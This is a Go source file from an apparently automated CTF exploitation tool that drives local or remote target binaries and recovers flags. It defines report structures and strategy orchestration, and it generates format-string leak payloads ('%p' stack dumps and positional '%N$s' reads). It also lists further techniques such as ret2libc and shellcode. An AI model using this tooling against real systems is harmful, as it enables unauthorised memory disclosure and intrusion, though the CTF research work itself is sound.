// Package solve attempts to recover a flag from a simple local CTF program by
// driving a confirmed vulnerability and extracting the disclosed secret.
//
// Two strategies are implemented:
//
//   - format_string: after internal/detect confirms input-dependent %p
//     expansion, send leak payloads and read the flag out of the transcript.
//   - stack_overwrite: brute-force a buffer overflow that either sets a guard
//     variable to a magic constant found in the binary or redirects control to
//     a flag-printing function, then read the flag the program prints.
//
// A flag counts only when it matches the configured pattern and is absent from
// the input that produced it, so echoing a supplied flag never registers as a
// solve, and a crash alone is never reported as success.
package solve

import (
	"context"
	"encoding/hex"
	"fmt"
	"os"
	"path/filepath"
	"runtime"
	"runtime/debug"
	"strings"
	"time"

	"github.com/MoriartyPuth/PwnProbes/internal/detect"
	"github.com/MoriartyPuth/PwnProbes/internal/execution"
	"github.com/MoriartyPuth/PwnProbes/internal/extract"
	"github.com/MoriartyPuth/PwnProbes/internal/inspect"
	"github.com/MoriartyPuth/PwnProbes/internal/runner"
)

// MaxStackArgs bounds the direct positional reads.
const MaxStackArgs = 40

// maxStackDumpWords sets the width of the %p stack dump. It is wider than the
// positional-read bound because a string held inline on the stack can sit past
// the first MaxStackArgs words; three bytes per word keeps it modest.
const maxStackDumpWords = 80

// Attempt records one payload, its transcript, and the flags it recovered.
// PayloadHex is the byte-exact payload; Payload is a display copy and may contain
// U+FFFD once serialized, so a consumer that needs the exact bytes uses
// PayloadHex (JSON cannot carry invalid UTF-8 verbatim).
type Attempt struct {
	Strategy   string              `json:"strategy"`
	Payload    string              `json:"payload"`
	PayloadHex string              `json:"payload_hex"`
	Note       string              `json:"note,omitempty"`
	Result     runner.Result       `json:"result"`
	Candidate  []extract.Candidate `json:"candidates,omitempty"`
	Recovered  []string            `json:"recovered,omitempty"`
}

// Report is the full record of a solve run. Solved is true only when at least
// one non-echoed flag matching the pattern was recovered.
type Report struct {
	Binary      inspect.Report    `json:"binary"`
	Detection   detect.Report     `json:"detection"`
	Pattern     string            `json:"pattern"`
	Environment Environment       `json:"environment"`
	Attempts    []Attempt         `json:"attempts"`
	Solved      bool              `json:"solved"`
	Flags       []string          `json:"flags"`
	Winning     *Attempt          `json:"winning_attempt,omitempty"`
	Timing      Timing            `json:"timing"`
	Plan        []PlannedStrategy `json:"plan,omitempty"`
	Rejected    []Rejection       `json:"rejected_strategies,omitempty"`
	// Plans are the inspectable per-strategy plans (roadmap §10) for the plannable
	// strategies eligible in this mode, produced without executing the target.
	// Distinct from Plan above, which is only the ranked id/cost order.
	Plans []Plan `json:"plans,omitempty"`
	// Chains are goal-directed composed capability chains (roadmap §30 PR 17):
	// cross-strategy hypotheses (e.g. a leak feeding ret2libc) toward a shell/flag,
	// each with its links' availability. Reported, not executed.
	Chains []ComposedChain `json:"chains,omitempty"`
	// Selection records strategies whose run order the composer changed, and why
	// (roadmap §30 follow-on): composition driving execution, explainably.
	Selection []SelectionNote `json:"selection,omitempty"`
	// Context is the shared TargetContext for the run: target identity,
	// capabilities, first-class findings (observations vs. interpretations), and
	// accumulated Knowledge. Additive; the legacy fields above are unchanged.
	Context *TargetContext `json:"context,omitempty"`
	// Verification is the RecoverFlag objective result, kept for compatibility.
	// Solved above stays authoritative; this grades progress toward the flag.
	Verification *Verification `json:"verification,omitempty"`
	// Execution records the backend that ran the target and its effective policy
	// (roadmap §13/§24), so a report states how the target was run and what the
	// backend does and does not enforce.
	Execution *execution.PolicySummary `json:"execution,omitempty"`
	// Objectives is the full generalized verification (roadmap §19/§20): the run
	// graded against every standard objective (RecoverFlag first), so partial
	// outcomes — a leak, a demonstrated write/control, a spawned shell — are
	// reported even when no flag was recovered.
	Objectives  []Verification `json:"objectives,omitempty"`
	Limitations []string       `json:"limitations"`
}

// PlannedStrategy is one entry in the deterministic plan: the strategy's id, its
// cost tier, and whether it was deferred behind cheaper strategies by ranking.
type PlannedStrategy struct {
	ID       string   `json:"id"`
	Cost     CostTier `json:"cost"`
	Deferred bool     `json:"deferred"`
}

// Environment captures the run's provenance so a result can be reproduced and
// compared: which build of the framework ran it, on what platform, against which
// transport, and under what per-run budget. It is descriptive metadata, not a
// claim about the target.
type Environment struct {
	Commit    string    `json:"commit,omitempty"`
	GoVersion string    `json:"go_version"`
	OS        string    `json:"os"`
	Arch      string    `json:"arch"`
	Mode      string    `json:"mode"`    // "local" or "remote"
	Backend   string    `json:"backend"` // execution backend that ran the target (e.g. "native")
	StartedAt time.Time `json:"started_at"`
	TimeoutMS int64     `json:"timeout_ms"` // per-run deadline (the strategy budget)
}

// Timing records where wall-clock time went so expensive strategy ordering is
// measurable rather than anecdotal. TotalMS is the whole run; Strategies lists
// each strategy in the order it ran with its own elapsed time and the number of
// attempts it recorded.
type Timing struct {
	TotalMS    int64            `json:"total_ms"`
	Strategies []StrategyTiming `json:"strategies"`
}

// StrategyTiming is the wall-clock cost and attempt count of one strategy
// invocation, in execution order.
type StrategyTiming struct {
	Name       string `json:"name"`
	DurationMS int64  `json:"duration_ms"`
	Attempts   int    `json:"attempts"`
}

// solver carries the shared inputs and the growing report across strategies.
type solver struct {
	ex      *extract.Extractor
	path    string
	workDir string
	timeout time.Duration
	remote  string // host:port for a remote target; empty means a local subprocess
	libc    string // explicit libc path for ret2libc; empty resolves the local one
	report  *Report
	exec    execution.Executor // how targets are run; defaults to execution.Native
	tc      *TargetContext     // shared state: identity, capabilities, findings, knowledge

	lastOutcome string // outcome of the most recent recorded attempt
}

// Solve runs each applicable strategy in turn, stopping at the first payload that
// recovers a non-echoed flag and reporting it as the reproducible winner. pattern
// selects the flag shape; an empty pattern uses extract.DefaultPattern. path is a
// local copy of the binary, used for static analysis in all modes. When remote is
// set (host:port) the exploit runs over a live TCP session; otherwise the target
// runs as a local subprocess in its own directory so a flag file beside it is
// readable.
func Solve(ctx context.Context, path, pattern, remote, libc string, timeout time.Duration) (report Report, err error) {
	start := time.Now()
	// tc is the shared state once static analysis has run. It is nil only on the
	// earliest error paths (before the binary is analyzed).
	var tc *TargetContext
	// On every return path: stamp total elapsed time, attach the final shared
	// context, and grade the run against the RecoverFlag objective. Solved stays
	// authoritative; this is an additive, graded reading of the same result.
	defer func() {
		report.Timing.TotalMS = time.Since(start).Milliseconds()
		if tc != nil {
			// Derive primitives from the evidence the run gathered, then grade the
			// objective. Both read the final findings/knowledge, so they run after
			// the strategies have recorded everything.
			tc.establishPrimitives()
			// Compose goal-directed capability chains from the final evidence,
			// static resolution, and knowledge (reasoning only; nothing executes).
			report.Chains = composeChains(tc, resolveRet2plt(tc))
			report.Context = tc
			// Verify against the full standard objective set. RecoverFlag is first
			// and is mirrored into Verification, so Solved and the legacy
			// verification field keep their exact meaning.
			out := outcomeFrom(&report, tc)
			report.Objectives = EvaluateObjectives(out)
			rf := report.Objectives[0]
			report.Verification = &rf
		}
	}()

	ex, err := extract.New(pattern)
	if err != nil {
		return report, fmt.Errorf("compile flag pattern: %w", err)
	}
	effectivePattern := pattern
	if effectivePattern == "" {
		effectivePattern = extract.DefaultPattern
	}
	binary, err := inspect.Analyze(path)
	if err != nil {
		return report, err
	}
	mode := "local"
	if remote != "" {
		mode = "remote"
	}
	report = Report{
		Binary:  binary,
		Pattern: effectivePattern,
		Environment: Environment{
			Commit:    buildCommit(),
			GoVersion: runtime.Version(),
			OS:        runtime.GOOS,
			Arch:      runtime.GOARCH,
			Mode:      mode,
			Backend:   execution.Native{}.BackendName(),
			StartedAt: start.UTC(),
			TimeoutMS: timeout.Milliseconds(),
		},
		Attempts: []Attempt{},
		Flags:    []string{},
		Limitations: []string{
			"strategies implemented: format-string read/GOT-overwrite/write-to-return-address, stack-overflow variable/return overwrite, two-argument ret2win ROP, ret2syscall execve ROP, ret2plt call of an imported function (system/exec) with an in-binary string argument, ROP-planner synthesis of multi-argument and chained calls, executable-stack shellcode, ret2libc, canary-bypass ret2win, PIE partial-overwrite (no leak), heap use-after-free function-pointer overwrite (prompt-driven numbered menu, size-prompted and index-driven allocators supported), and symbolic-execution solving of logic/argv/stdin puzzles (angr, when installed)",
			"leaked-address strategies run over a live session (local subprocess or remote TCP), so they work with ASLR enabled",
			"a recovered flag must match the configured pattern and be absent from the payload that produced it",
			"failure to recover a flag does not prove the target is unexploitable",
		},
	}
	tc = newTargetContext(binary, path, mode, remote)
	s := &solver{ex: ex, path: path, workDir: filepath.Dir(path), timeout: timeout, remote: remote, libc: libc, report: &report, exec: execution.Native{}, tc: tc}
	ps := execution.Summarize(execution.Native{}, execution.DefaultPolicy(timeout))
	report.Execution = &ps
	reg := s.buildRegistry()

	if remote != "" {
		report.Limitations = append(report.Limitations, "remote mode runs the session strategies (shellcode, ret2libc, overflow-to-shell); it assumes the local binary copy matches the remote, and ret2libc needs a matching libc (--libc)")
		// Leak strategies first: they gate on protections and skip fast when not
		// applicable. The overflow brute force is far more costly per attempt, so
		// it runs last and only when the targeted strategies did not apply.
		run, rejected := reg.eligible(ModeRemote)
		report.Rejected = rejected
		run = s.applyComposition(run, composeChains(tc, resolveRet2plt(tc)))
		report.Plans = s.collectPlans(ModeRemote, reg)
		return s.runStrategies(ctx, run)
	}

	// Local mode: run the one-shot detection and strategies, then the session ones.
	detection, err := detect.Probe(ctx, path, timeout)
	if err != nil {
		return report, err
	}
	report.Detection = detection
	// Re-express the detector's findings in the first-class evidence model,
	// preserving its honesty: a crash stays an observation, never an overflow
	// claim. The detector itself is unchanged.
	tc.Findings = append(tc.Findings, translateDetection(detection, time.Now())...)

	if hasFormatString(detection) {
		if done, err := s.runStrategy(ctx, s.formatStrategy()); err != nil {
			return report, err
		} else if done {
			return report, nil
		}
	} else {
		report.Limitations = append(report.Limitations, "no confirmed format-string behavior; format-string strategy skipped")
	}

	if !binary.ExecutionSupported {
		report.Limitations = append(report.Limitations, "execution unsupported for this target; local exploitation strategies skipped")
		return report, nil
	}
	run, rejected := reg.eligible(ModeLocal)
	report.Rejected = rejected
	run = s.applyComposition(run, composeChains(tc, resolveRet2plt(tc)))
	report.Plans = s.collectPlans(ModeLocal, reg)
	return s.runStrategies(ctx, run)
}

// PlanOnly builds the shared context and the candidate plans for a target
// without executing it: no detection probe and no strategy Run, so nothing
// touches the target (roadmap §28.2, "pure planning does not execute targets").
// It backs `pwnprobe solve --plan-only` and the later `plan` command. remote
// selects the mode whose eligible plannable strategies are reported.
func PlanOnly(ctx context.Context, path, remote, libc string) (Report, error) {
	binary, err := inspect.Analyze(path)
	if err != nil {
		return Report{}, err
	}
	mode := "local"
	planMode := ModeLocal
	if remote != "" {
		mode, planMode = "remote", ModeRemote
	}
	report := Report{
		Binary: binary,
		Environment: Environment{
			Commit:    buildCommit(),
			GoVersion: runtime.Version(),
			OS:        runtime.GOOS,
			Arch:      runtime.GOARCH,
			Mode:      mode,
			Backend:   execution.Native{}.BackendName(),
			StartedAt: time.Now().UTC(),
		},
		Attempts: []Attempt{},
		Flags:    []string{},
		Limitations: []string{
			"plan-only: the target was not executed; plans show the strategies' intent and static preconditions, and execution verifies the rest",
		},
	}
	tc := newTargetContext(binary, path, mode, remote)
	s := &solver{path: path, workDir: filepath.Dir(path), remote: remote, libc: libc, report: &report, tc: tc}
	reg := s.buildRegistry()
	report.Plans = s.collectPlans(planMode, reg)
	report.Chains = composeChains(tc, resolveRet2plt(tc))
	report.Context = tc
	return report, nil
}

// runStrategies runs each strategy in order, stopping at the first that solves.
// It is the single place local and remote modes converge on, so timing is
// recorded uniformly.
func (s *solver) runStrategies(ctx context.Context, strategies []Strategy) (Report, error) {
	// Record the deterministic plan (ranked order) before running, so a report
	// shows the intended sequence even if the run stops early on the deadline.
	for _, st := range strategies {
		s.report.Plan = append(s.report.Plan, PlannedStrategy{
			ID:       st.ID(),
			Cost:     st.Cost().Tier,
			Deferred: st.Cost().Expensive,
		})
	}
	for _, st := range strategies {
		// Enforce the global deadline between strategies: once the budget is
		// spent, stop rather than starting another strategy.
		if err := ctx.Err(); err != nil {
			s.report.Limitations = append(s.report.Limitations,
				"global deadline reached; remaining strategies not attempted: "+remainingFrom(strategies, st.ID()))
			return *s.report, nil
		}
		if done, err := s.runStrategy(ctx, st); err != nil {
			return *s.report, err
		} else if done {
			return *s.report, nil
		}
	}
	return *s.report, nil
}

// remainingFrom lists the strategy ids from id onward, for a clear limitation
// message when the deadline cuts a run short.
func remainingFrom(strategies []Strategy, id string) string {
	var out []string
	seen := false
	for _, st := range strategies {
		if st.ID() == id {
			seen = true
		}
		if seen {
			out = append(out, st.ID())
		}
	}
	return strings.Join(out, ", ")
}

// runStrategy invokes one strategy and records its wall-clock cost and how many
// attempts it added, in execution order. Timing is observed even when a strategy
// skips fast (it still records a near-zero entry), so a report shows what ran.
func (s *solver) runStrategy(ctx context.Context, st Strategy) (bool, error) {
	before := len(s.report.Attempts)
	start := time.Now()
	done, err := st.Run(ctx)
	s.report.Timing.Strategies = append(s.report.Timing.Strategies, StrategyTiming{
		Name:       st.ID(),
		DurationMS: time.Since(start).Milliseconds(),
		Attempts:   len(s.report.Attempts) - before,
	})
	return done, err
}

// buildCommit reports the VCS revision this binary was built from, when the Go
// toolchain embedded it (a plain `go build` of a checkout does). It can be
// overridden with PWNPROBE_COMMIT for builds that strip VCS stamping. An empty
// string means the revision is unknown, never a fabricated value.
func buildCommit() string {
	if c := os.Getenv("PWNPROBE_COMMIT"); c != "" {
		return c
	}
	info, ok := debug.ReadBuildInfo()
	if !ok {
		return ""
	}
	for _, s := range info.Settings {
		if s.Key == "vcs.revision" {
			return s.Value
		}
	}
	return ""
}

// attempt runs one payload, extracts flags, records the attempt, and, when a
// non-echoed flag is recovered, finalizes the report as solved. It returns true
// once the report is solved so the caller can stop.
func (s *solver) attempt(ctx context.Context, strategy, note string, payload []byte, decodeLeak bool) (bool, error) {
	result, err := s.exec.Run(ctx, execution.Request{Program: s.path, Input: payload, Timeout: s.timeout, WorkDir: s.workDir})
	if err != nil {
		return false, err
	}
	cands := s.ex.Find(result.Stdout, payload, "stdout")
	cands = append(cands, s.ex.Find(result.Stderr, payload, "stderr")...)
	if decodeLeak {
		if decoded := extract.DecodeLeak(result.Stdout); decoded != "" {
			// Compare the decoded candidate against the decoded input too, so an
			// echoed encoding (hex the program reflected) is caught as an echo
			// rather than counted as a recovered flag.
			echoInput := append(append([]byte{}, payload...), extract.DecodeLeak(string(payload))...)
			cands = append(cands, s.ex.Find(decoded, echoInput, "stack_leak")...)
		}
	}
	return s.finalize(strategy, note, payload, result, cands), nil
}

// finalize records an attempt and, when it recovered a non-echoed flag, marks the
// report solved. It stores the byte-exact payload as hex (PayloadHex) alongside
// the display string, since JSON cannot carry invalid UTF-8 verbatim.
func (s *solver) finalize(strategy, note string, payload []byte, result runner.Result, cands []extract.Candidate) bool {
	s.lastOutcome = result.Outcome
	recovered := extract.Recovered(cands)
	a := Attempt{
		Strategy:   strategy,
		Payload:    string(payload),
		PayloadHex: hex.EncodeToString(payload),
		Note:       note,
		Result:     result,
		Candidate:  cands,
		Recovered:  recovered,
	}
	s.report.Attempts = append(s.report.Attempts, a)
	if len(recovered) > 0 {
		s.report.Solved = true
		s.report.Flags = recovered
		winner := a
		s.report.Winning = &winner
		if s.tc != nil {
			// A recovered non-echoed flag is the objective met: record it as a
			// first-class finding at the top of the verification ladder, with the
			// winning strategy as provenance.
			s.tc.addFinding(Finding{
				ID:         findingID(strategy, "flag", len(s.tc.Findings)),
				Kind:       FindingFlag,
				Status:     StatusObjectiveMet,
				Confidence: 1.0,
				Source:     strategy,
				Evidence:   []Observation{{Type: "recovered_flags", Value: recovered, Timestamp: time.Now()}},
			})
		}
		return true
	}
	return false
}

func hasFormatString(d detect.Report) bool {
	for _, f := range d.Findings {
		if f.Kind == "format_string" && f.Status == "confirmed_behavior" {
			return true
		}
	}
	return false
}

type fmtPayload struct{ name, payload string }

// formatStringPayloads orders the format-string attempts from safest to most
// direct. The stack dump cannot crash and reassembles ASCII from pointers. Each
// positional %s read is tried on its own: batching them into one line lets an
// early bad pointer crash the target before a later position reaches the flag.
func formatStringPayloads() []fmtPayload {
	payloads := []fmtPayload{{"stack_dump", strings.Repeat("%p.", maxStackDumpWords) + "\n"}}
	for i := 1; i <= MaxStackArgs; i++ {
		payloads = append(payloads, fmtPayload{
			name:    fmt.Sprintf("string_read_%d", i),
			payload: fmt.Sprintf("%%%d$s\n", i),
		})
	}
	return append(payloads, fmtPayload{"leading_string_read", "%s\n"})
}

// formatStringStrategy sends leak payloads in increasing aggressiveness. The
// stack dump rarely crashes and decodes to ASCII; the direct %s reads print a
// flag pointer straight to stdout but can crash on a non-pointer argument, so
// they run after the dump. Every payload is a single reproducible line.
func (s *solver) formatStringStrategy(ctx context.Context) (bool, error) {
	for _, p := range formatStringPayloads() {
		if err := ctx.Err(); err != nil {
			return false, err
		}
		if done, err := s.attempt(ctx, p.name, "", []byte(p.payload), true); err != nil || done {
			return done, err
		}
	}
	return false, nil
}
